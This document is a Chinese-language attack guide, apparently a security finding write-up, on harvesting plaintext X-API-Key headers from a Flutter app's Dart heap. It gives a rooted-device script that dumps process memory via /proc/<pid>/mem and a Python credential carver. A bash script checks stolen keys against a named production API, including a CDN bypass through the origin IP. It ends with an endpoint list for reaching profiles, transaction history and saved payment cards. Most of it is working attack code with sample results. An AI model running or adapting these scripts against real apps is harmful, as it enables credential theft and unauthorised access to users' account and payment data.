# Flutter(Dart) App 内存镜像 → 明文 X-API-Key 收割 → 业务面全开

## 0. 为什么可行

Dart 的 `dart:io HttpClient` 把「请求行 + 全部 header」以**明文字符串**分配在
`rw-p ... [anon:dart-heap]` / `[anon:dart-zone]` 段。只要在请求发出前后的时间窗里
`dd /proc/<pid>/mem`，就能直接读到 header 原值 —— 无需解密、无需 hook、
无需静态分析 `libapp.so`。

实测命中形态（dart-heap 段内，前后是 Dart 对象头二进制，中间就是整段 HTTP 文本）：

```
GET /app/api/v1/integrity/nonce HTTP/1.1\r\n
user-agent: Dart/3.10 (dart:io)\r\n
accept: application/json\r\n
x-api-key: <REDACTED-44B-BASE64>\r\n     ← 44 字符 base64，b64decode 得 32 字节
accept-encoding: gzip\r\n
host: marketplace-api.oneplace-platform.com\r\n
content-type: application/json\r\n
\r\n
```

同一 key 在**另一个 heap 段的独立偏移**再次出现（不在同一 4KB 页、不在同一段），
这是「非偶然字节」的最强信号。

---

## 1. 前置

1. 目标 App 是 Flutter 构建 —— `maps` 里有 `[anon:dart-heap]` / `[anon:dart-zone]` 即可确认。
2. 能读 `/proc/<pid>/mem` —— 真 root（Magisk 等）。`run-as` 不够；部分 ROM 的
   `adb root` 也拿不到别的 app 的 mem。
3. App 处于「刚发过请求」的状态。请求头字符串在 heap 里存活窗口很短，必须在
   App 的某个网络动作（刷新首页 / 进礼品卡目录 / 登录）触发的**同时**采样，
   并且**循环多轮**。命中一轮即可。
4. 本机侧 `curl` 一律 `--noproxy '*'`；Python 用 `requests.Session().trust_env = False`。
   走代理是这类任务最常见的假阴性来源（403 变成代理错误页）。

---

## 2. 设备侧：并行 dump 全部 dart 段 + 单轮判命中

```sh
#!/system/bin/sh
# hitalldart.sh <pid> <tag>
# 并行 dd 全部 rw-p dart 段；只要任一段命中 marker 就保留全部段
PID=$1; TAG=$2; OUT=/data/local/tmp/dump/$TAG
rm -rf $OUT; mkdir -p $OUT
grep -E '^[0-9a-f]+-[0-9a-f]+ rw-p.*dart' /proc/$PID/maps > $OUT/maps.txt
while read range perms off dev inode path; do
  start=${range%%-*}; end=${range##*-}
  sb=$(printf '%d' "0x${start%???}"); eb=$(printf '%d' "0x${end%???}")
  cnt=$((eb-sb+1)); [ "$cnt" -le 0 ] && continue
  dd if=/proc/$PID/mem bs=4096 skip=$sb count=$cnt of=$OUT/f_$start.bin 2>/dev/null &
done < $OUT/maps.txt
wait
grep -alE 'x-api-key|X-API-Key|authorization|Authorization' $OUT/f_*.bin 2>/dev/null > $OUT/WHICH.txt
[ -s $OUT/WHICH.txt ] && echo HIT || rm -rf $OUT
```

要点：

- `bs=4096 skip=$sb` 里 `sb`/`eb` 是**页号**（截掉十六进制末三位再转十进制），
  不是字节偏移 —— 写错会读到空文件。
- `&` 并行 + `wait`：串行 dd 一个 20~30 段的 Flutter 进程要几十秒，早错过了窗口。
- 命中就 `adb pull` 整个目录，**不要**只 pull 命中的那一份（多段互证很有价值）。

循环采样：

```sh
for i in $(seq 1 30); do
  sh /data/local/tmp/hitalldart.sh <pid> A_$i && break
  sleep 0.5
done
adb pull /data/local/tmp/dump/A_* ./
```

---

## 3. 本机侧：从镜像里还原完整明文请求

```python
#!/usr/bin/env python3
"""dart_heap_key_hunt.py —— 从 dart-heap 镜像还原明文 HTTP 请求 + 收割凭据"""
import sys, os, re, glob, argparse

DEFAULT_MARKERS = ["x-api-key", "x-integrity-token", "authorization",
                   "x-platform", "api_key", "apikey"]
REQ_START   = re.compile(rb"(?:GET|POST|PUT|DELETE|PATCH|HEAD) /[^\r\n ]{0,300} HTTP/1\.[01]\r\n")
HEADER_LINE = re.compile(rb"^[!-9;-~]{1,80}:[ \t]?[ -~]{0,800}\r?\n$")
CRED_LOOK   = re.compile(rb"[A-Za-z0-9+/=_\-\.]{20,200}")

def printable(b):
    return "".join(chr(c) if 32 <= c < 127 else "." for c in b)

def extract_requests(buf):
    """把完整的 HTTP/1.x 明文请求抠出来（逐行吃 header，撞到二进制就停）"""
    out = []
    for m in REQ_START.finditer(buf):
        start, pos = m.start(), m.end()
        while pos < len(buf):
            nl = buf.find(b"\r\n", pos)
            if nl < 0: break
            line = buf[pos:nl + 2]
            if line == b"\r\n":            # header 结束
                pos = nl + 2; break
            if not HEADER_LINE.match(line):  # 撞到二进制
                break
            pos = nl + 2
        out.append((start, buf[start:min(pos, start + 8192)]))
    return out

def looks_like_cred(v):
    has_alpha = any(65 <= c <= 90 or 97 <= c <= 122 for c in v)
    has_other = any(48 <= c <= 57 for c in v) or any(c in b"=+/" for c in v)
    return len(v) >= 24 and has_alpha and has_other

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("files", nargs="+")
    ap.add_argument("--marker", action="append", default=None)
    ap.add_argument("--ctx", type=int, default=256)
    a = ap.parse_args()
    markers = [m.lower().encode() for m in (a.marker or DEFAULT_MARKERS)]

    files = []
    for f in a.files:
        files.extend(sorted(glob.glob(f)) if any(c in f for c in "*?[") else [f])

    total = 0
    for path in files:
        buf = open(path, "rb").read(); total += len(buf); low = buf.lower()
        hits = []
        for mk in markers:
            i = low.find(mk)
            while i >= 0:
                hits.append((i, mk)); i = low.find(mk, i + 1)
        hits.sort()

        for off, req in extract_requests(buf):       # ① 完整请求，最有用
            if any(mk in req.lower() for mk in markers):
                print(f"[REQ] {os.path.basename(path)}@{off} :: {printable(req)}")

        for off, mk in hits[:200]:                   # ② marker + 上下文
            s = max(0, off - a.ctx // 2); e = min(len(buf), off + a.ctx)
            print(f"[MARKER] {os.path.basename(path)}@{off} ({mk.decode()}) :: {printable(buf[s:e])}")
            for c in CRED_LOOK.finditer(buf[off:min(len(buf), off + 4096)]):   # ③ 凭据候选
                if looks_like_cred(c.group()):
                    print(f"[CAND] {os.path.basename(path)}@{off + c.start()} :: "
                          f"{c.group().decode(errors='replace')}")
                    break
    print(f"\n=== TOTAL SCANNED {total} bytes across {len(files)} segments ===")

if __name__ == "__main__":
    main()
```

用法：

```sh
python3 dart_heap_key_hunt.py './A_*/f_*.bin'
python3 dart_heap_key_hunt.py './A_*/f_*.bin' --marker x-api-key --marker authorization
```

输出里 `[REQ]` 那一行可以直接改写成 curl / requests；
`[CAND]` 是 marker 后面紧跟的凭据串。

---

## 4. 三态 oracle：判定候选 key 是否真的被接受

**关键点：不要只看「有 200」。** 用同一 URL、同一 body、只换 key 发三发：

| 组 | 请求 | 期望回显 | 含义 |
|---|---|---|---|
| A | 不带 `X-API-Key` | `403` + `{"error":"Forbidden","message":"API key is required","status":403}` | 门存在 |
| B | 随机假 key | `403` + `{"error":"Forbidden","message":"Invalid API key","status":403}` | 门认这个头、但拒绝该值 |
| C | **候选 key** | **非 403**，通常 `400` + `{"code":"400","reason":"BAD_REQUEST",...,"data":{"deviceInfo":"Device info is required"}}` | **越过前置门，落到业务 handler 的参数校验层 = 命中** |

**只有 C 才叫突破。** C 若仍 `403/88B Invalid API key` ⇒ key 已随构建轮换或抄错，回 Step 1 重取。

脚本：

```bash
#!/usr/bin/env bash
# verify_apikey_oracle.sh —— 三态 oracle 判定 X-API-Key 是否真被服务端接受
set -u
HOST="${HOST:-<api-host>}"
API="${API:-/app/api/v1/auth/login}"
METHOD="${METHOD:-POST}"
BODY="${BODY:-{\"email\":\"probe@example.invalid\",\"password\":\"x\"}}"
ORIGIN_IP="${ORIGIN_IP:-}"          # 有源站 IP 就钉 IP 复测，排除 CDN 层伪影
K="${K:?需要 K=<候选 API key>}"
UA="${UA:-Dart/3.10 (dart:io)}"

RESOLVE=(); [ -n "$ORIGIN_IP" ] && RESOLVE=(--resolve "$HOST:443:$ORIGIN_IP")

hit() {
  local label="$1" key="$2" disp="$3"
  local hdrs=(-H "Content-Type: application/json" -H "accept: application/json" -A "$UA")
  [ -n "$key" ] && hdrs+=(-H "X-API-Key: $key")
  echo "---- [$label] $disp"
  if [ "$METHOD" = "GET" ]; then
    curl -sk --noproxy '*' -m 25 -o /tmp/.ok.body -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
      "${RESOLVE[@]}" "${hdrs[@]}" "https://$HOST$API"
  else
    curl -sk --noproxy '*' -m 25 -o /tmp/.ok.body -w 'HTTP=%{http_code} SIZE=%{size_download}\n' \
      "${RESOLVE[@]}" "${hdrs[@]}" -X "$METHOD" --data "$BODY" "https://$HOST$API"
  fi
  head -c 400 /tmp/.ok.body; echo; echo
}

hit "A_no_key"    ""                   "无 key（期望 403 / API key is required）"
hit "B_fake_key"  "AAAAinvalidkeyAAAA" "假 key（期望 403 / Invalid API key）"
hit "C_candidate" "$K"                 "候选 key（期望非 403 = 命中）"
```

**必做的源站复核**（绕 CDN，排除边缘层改写/伪造）：

```sh
curl -sk --noproxy '*' --resolve <api-host>:443:<ORIGIN_IP> \
  -H "X-API-Key: $K" -H 'accept: application/json' \
  "https://<api-host>/app/api/v1/integrity/nonce"
# 期望与走 CDN 的响应逐字节同态（仅 timestamp 不同）
```

---

## 5. 门破之后的业务面摸法（读多写少，按这个顺序）

```
GET /app/api/v1/integrity/nonce            → 200 {"nonce":"...","expiresIn":300}   ← 最稳活体判据
GET /app/api/v1/profile                    → 200 账号对象（验 Bearer 与会话是否匹配）
GET /app/api/v1/transactions/history       → 200 交易流水 + 分页
GET /app/api/v1/reloadly/gift-cards/brands → 200 完整品牌目录（brandId/brandName/categoryName）
GET /app/api/v1/reloadly/gift-cards/{id}   → 200 单品档位/价格/折扣/支付方式
GET /app/api/v1/payments/saved-cards       → 200 已存卡
GET /app/api/v1/notifications              → 200 通知
```

实测回显（本条 finding 的原始证据，key/账号已脱敏）：

```
A) 无 key   : 403/92   {"error":"Forbidden","message":"API key is required","status":403}
B) 假 key   : 403/88   {"error":"Forbidden","message":"Invalid API key","status":403}
C) 候选 key : 400/217  {"code":"400","reason":"BAD_REQUEST","status":"Bad Request",
                        "message":"Invalid request format or parameters",
                        "data":{"deviceInfo":"Device info is required"}}
D) nonce    : 200/235  {"code":"200","reason":"SUCCESS","data":{"nonce":"<REDACTED>","expiresIn":300}}
E) profile  : 200/434  {"data":{"accountId":<REDACTED>,"customUserId":"<REDACTED>",
                        "email":"<REDACTED>","isActive":true}}
F) 礼品卡目录: 200/24439 {"data":{"brands":[{"brandId":1,"brandName":"1-800-PetSupplies",
                        "categoryName":"Shopping"}, ...]}}
G) 单品      : 200      {"productId":3627,"productName":"Airalo eSIM Global US","brand":"Airalo",
                        "pricingOptions":[{"recipientAmount":5.0,...},{"recipientAmount":50.0,...}],
                        "discountPercentage":7.50,
                        "paymentOptions":[{"paymentMethod":"CARD","type":"STRIPE","gateway":"STRIPE",
                                          "enabled":true}]}
```

「C 的回显比 A/B 长、且 code 从 403 变 400 并点名业务字段」是关键——服务端已经接受了认证，
在抱怨业务参数。

---

## 6. 失败原因 / 边界

1. **全 000 / 超时 / 代理错误页** → 忘了 `--noproxy '*'`。这是第一位原因。
2. **扫不到任何 marker** → 只 dump 了一轮，或只 dump 单个段。dart-heap 常有 20~30 段，
   必须全 dump；且要在 App 真在发请求时采样。
3. **只看到 44 字符 base64 片段**（`[CAND]`），看不到完整请求 → 正常，先取值再验。
4. **C 也是 403/88** → key 已轮换，重取；这类 key 随构建更新，**不要写死**。
5. **未注册路由返回 404** → 别把 `/app/api/v1/app/config` 之类 404 当成 key 失效，
   验钥只认 nonce / profile 这类已知端点。
6. **`/proc/<pid>/mem` 读失败** → 需要真 root；`run-as` 和部分 ROM 的 `adb root` 不够。
7. 同族目标如果 API 层还叠加了第二重门（如 Bearer 会话、设备指纹），
   key 破门只等于「到达业务 handler」，后续仍需一个真实账号的 access token。